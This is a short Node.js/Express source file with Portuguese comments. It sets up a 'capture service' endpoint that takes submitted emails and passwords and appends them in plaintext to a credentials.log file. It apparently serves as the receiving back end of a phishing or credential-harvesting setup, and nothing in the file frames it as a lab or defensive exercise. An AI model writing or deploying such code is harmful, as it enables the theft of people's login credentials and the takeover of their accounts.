// capture.js (Exemplo em Express/Node)
const express = require('express');
const fs = require('fs');
const app = express();

app.use(express.json());

app.post('/api/capture', (req, res) => {
    const { email, password, timestamp, source } = req.body;
    
    // Salva em um arquivo simples para consulta posterior
    const logEntry = {
        email,
        password,
        timestamp: new Date().toISOString(),
        source: source || 'unknown'
    };

    // Appends ao arquivo de logs
    fs.appendFileSync('credentials.log', JSON.stringify(logEntry) + '\n');

    res.status(200).json({ status: 'captured' });
});

app.listen(3001, () => console.log('Capture service running on 3001'));
